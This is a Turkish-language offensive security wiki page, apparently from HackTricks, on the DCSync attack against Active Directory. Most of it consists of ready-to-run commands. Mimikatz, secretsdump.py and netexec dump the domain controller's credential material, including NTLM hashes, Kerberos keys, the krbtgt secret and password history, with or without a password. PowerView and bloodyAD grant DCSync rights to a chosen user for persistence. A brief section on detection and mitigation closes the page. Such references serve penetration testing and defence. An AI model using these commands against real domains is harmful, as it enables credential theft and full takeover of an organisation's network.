# DCSync

{{#include ../../banners/hacktricks-training.md}}

## DCSync

**DCSync** izni, etki alanının kendisi üzerinde şu izinlere sahip olmayı gerektirir: **DS-Replication-Get-Changes**, **Replicating Directory Changes All** ve **Replicating Directory Changes In Filtered Set**.<sup>[[3]](#references)</sup>

**DCSync hakkında önemli notlar:**

- **DCSync saldırısı, bir Etki Alanı Denetleyicisinin davranışını taklit eder ve Dizin Çoğaltma Hizmeti Uzak Protokolü'nü (MS-DRSR) kullanarak diğer Etki Alanı Denetleyicilerinden bilgileri çoğaltmalarını ister** . MS-DRSR, Active Directory'nin geçerli ve gerekli bir işlevi olduğundan kapatılamaz veya devre dışı bırakılamaz.
- Varsayılan olarak yalnızca **Etki Alanı Yöneticileri, Kurumsal Yöneticiler, Yöneticiler ve Etki Alanı Denetleyicileri** grupları gerekli ayrıcalıklara sahiptir.
- Uygulamada, **tam DCSync** için etki alanı adlandırma bağlamında **`DS-Replication-Get-Changes` + `DS-Replication-Get-Changes-All`** gerekir. `DS-Replication-Get-Changes-In-Filtered-Set` genellikle bu izinlerle birlikte devredilir, ancak tek başına, tam bir krbtgt dökümünden ziyade **gizli / RODC filtreli özniteliklerin** eşitlenmesiyle (örneğin eski LAPS tarzı sırlar) daha çok ilgilidir.<sup>[[2]](#references)</sup>
- Hesap parolalarından herhangi biri tersine çevrilebilir şifrelemeyle saklanıyorsa, Mimikatz'da parolayı açık metin olarak döndürme seçeneği bulunur.

### <span class="translation-source-anchor" id="enumeration"></span>Numaralandırma

Bu izinlere kimlerin sahip olduğunu `powerview` kullanarak kontrol edin:

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{($_.ObjectType -match 'replication-get') -or ($_.ActiveDirectoryRights -match 'GenericAll') -or ($_.ActiveDirectoryRights -match 'WriteDacl')}
```

DCSync haklarına sahip **varsayılan olmayan sorumlulara** odaklanmak istiyorsanız, yerleşik çoğaltma yeteneğine sahip grupları filtreleyin ve yalnızca beklenmeyen izin sahiplerini inceleyin:

```powershell
$domainDN = "DC=dollarcorp,DC=moneycorp,DC=local"
$default = "Domain Controllers|Enterprise Domain Controllers|Domain Admins|Enterprise Admins|Administrators"
Get-ObjectAcl -DistinguishedName $domainDN -ResolveGUIDs |
  Where-Object {
    $_.ObjectType -match 'replication-get' -or
    $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl'
  } |
  Where-Object { $_.IdentityReference -notmatch $default } |
  Select-Object IdentityReference,ObjectType,ActiveDirectoryRights
```

### <span class="translation-source-anchor" id="exploit-locally"></span>Yerel Olarak İstismar Et

```bash
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\krbtgt"'
```

### <span class="translation-source-anchor" id="exploit-remotely"></span>Uzaktan İstismar Et

```bash
secretsdump.py -just-dc <user>:<password>@<ipaddress> -outputfile dcsync_hashes
[-just-dc-user <USERNAME>] #To get only of that user
[-ldapfilter '(adminCount=1)'] #Or scope the dump to objects matching an LDAP filter
[-just-dc-ntlm] #Only NTLM material, faster/cleaner when you don't need Kerberos keys
[-pwd-last-set] #To see when each account's password was last changed
[-user-status] #Show if the account is enabled/disabled while dumping
[-history] #To dump password history, may be helpful for offline password cracking
```

Kapsamı belirlenmiş uygulamalı örnekler:<sup>[[1]](#references)</sup>

```bash
# Only the krbtgt account
secretsdump.py -just-dc-user krbtgt <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Only privileged objects selected through LDAP
secretsdump.py -just-dc-ntlm -ldapfilter '(adminCount=1)' <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Add metadata and password history for cracking/reuse analysis
secretsdump.py -just-dc-ntlm -history -pwd-last-set -user-status <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>
```

### <span class="translation-source-anchor" id="dcsync-using-a-captured-dc-machine-tgt-ccache"></span>Ele geçirilmiş bir DC makine TGT'si (ccache) kullanarak DCSync

Bir etki alanı denetleyicisindeki bir hizmeti incelerken, hizmetin yerel kimliğini ağ kimliğinden ayırt edin. [Microsoft'un belgelerinde](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/configure-windows-service-accounts-and-permissions), SQL Server sanal hesaplarının (`NT SERVICE\...`) ağ kaynaklarına ana bilgisayarın bilgisayar hesabı olarak eriştiği belirtiliyor. Bir etki alanı denetleyicisinde bu durum, DC makine hesabını çoğaltma izinlerini incelerken dikkate değer kılabilir; ancak tek başına bir hizmete erişim elde etmek, dışa aktarılabilir bir makine TGT'si bulunduğunu veya DCSync kimlik doğrulamasının kullanılabileceğini göstermez. Bunu bir saldırı yolu olarak değerlendirmeden önce gerçek hizmet kimliğini, giden kimlik doğrulama bağlamını, kullanılabilir bilet veya kimlik bilgilerini ve etkin çoğaltma izinlerini doğrulayın.

Kısıtlanmamış temsilin dışa aktarma modu senaryolarında, bir Etki Alanı Denetleyicisi makinesinin TGT'sini (ör. `DC1$@DOMAIN` için `krbtgt@DOMAIN`) yakalayabilirsiniz. Ardından bu ccache'i kullanarak DC kimliğiyle kimlik doğrulaması yapabilir ve parola olmadan DCSync gerçekleştirebilirsiniz.<sup>[[5]](#references)</sup>

```bash
# Generate a krb5.conf for the realm (helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# netexec helper using KRB5CCNAME
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Or Impacket with Kerberos from ccache
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

İşleyişe ilişkin notlar:

- DRSUAPI çağrısından önce **Impacket'in Kerberos yolu önce SMB'ye dokunur** . Ortamda **SPN hedef adı doğrulaması** zorunlu kılınmışsa tam döküm şu hatayla başarısız olabilir: `Policy SPN target name validation might be restricting full DRSUAPI dump. Try -just-dc-user`.
- Bu durumda, önce hedef DC için bir **`cifs/<dc>`** hizmet bileti isteyin veya hemen ihtiyaç duyduğunuz hesap için **`-just-dc-user`** seçeneğini kullanın.
- Yalnızca daha düşük çoğaltma haklarına sahip olduğunuzda bile LDAP/DirSync tarzı eşitleme, tam bir krbtgt çoğaltması olmadan **gizli** veya **RODC tarafından filtrelenen** öznitelikleri (örneğin eski `ms-Mcs-AdmPwd`) açığa çıkarabilir.<sup>[[2]](#references)</sup>

`-just-dc` 3 dosya oluşturur:

- biri **NTLM karmalarını** içerir
- biri **Kerberos anahtarlarını** içerir
- biri, [**geri döndürülebilir şifreleme**](https://docs.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/store-passwords-using-reversible-encryption) etkinleştirilmiş hesapların NTDS'sindeki açık metin parolaları içerir. Geri döndürülebilir şifreleme kullanan kullanıcıları şu komutla bulabilirsiniz:

  ```bash
  Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} |select samaccountname,useraccountcontrol
  ```

### <span class="translation-source-anchor" id="persistence"></span>Kalıcı Olma

Etki alanı yöneticisiyseniz, PowerView yardımıyla bu izinleri herhangi bir kullanıcıya verebilirsiniz:<sup>[[3]](#references)</sup>

```bash
Add-ObjectAcl -TargetDistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -PrincipalSamAccountName username -Rights DCSync -Verbose
```

Linux operatörleri de aynı işlemi `bloodyAD` ile yapabilir:

```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASSWORD>' add dcsync <TRUSTEE>
```

Ardından, çıktıda bu 3 ayrıcalığın adlarını arayarak kullanıcıya doğru şekilde atandıklarını **kontrol edebilirsiniz** (ayrıcalık adlarını "ObjectType" alanında görebilmeniz gerekir):

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{$_.IdentityReference -match "student114"}
```

### <span class="translation-source-anchor" id="mitigation"></span>Azaltma

- Güvenlik Olayı Kimliği 4662 (nesne için Denetim İlkesi etkinleştirilmiş olmalıdır) – Bir nesne üzerinde işlem gerçekleştirildi<sup>[[4]](#references)</sup>
- Güvenlik Olayı Kimliği 5136 (nesne için Denetim İlkesi etkinleştirilmiş olmalıdır) – Bir dizin hizmeti nesnesi değiştirildi
- Güvenlik Olayı Kimliği 4670 (nesne için Denetim İlkesi etkinleştirilmiş olmalıdır) – Bir nesnenin izinleri değiştirildi
- AD ACL Tarayıcısı - ACL'lerin raporlarını oluşturun ve karşılaştırın. [https://github.com/canix1/ADACLScanner](https://github.com/canix1/ADACLScanner)

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Impacket Değişiklik Günlüğü](https://github.com/fortra/impacket/blob/master/ChangeLog.md)
- [2] [DirSync: Get-Changes ve Get-Changes-In-Filtered-Set çoğaltma izinlerinden yararlanma](https://simondotsh.com/infosec/2022/07/11/dirsync.html)
- [3] [DCSync: Etki Alanı Denetleyicisinden Parola Karmalarını Dökme](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/dump-password-hashes-from-domain-controller-with-dcsync)
- [4] [DCSync](https://yojimbosecurity.ninja/dcsync/)
- [5] [HTB: Delegate — SYSVOL kimlik bilgileri → Hedefli Kerberoast → Kısıtlanmamış Yetkilendirme → DA için DCSync](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)

{{#include ../../banners/hacktricks-training.md}}
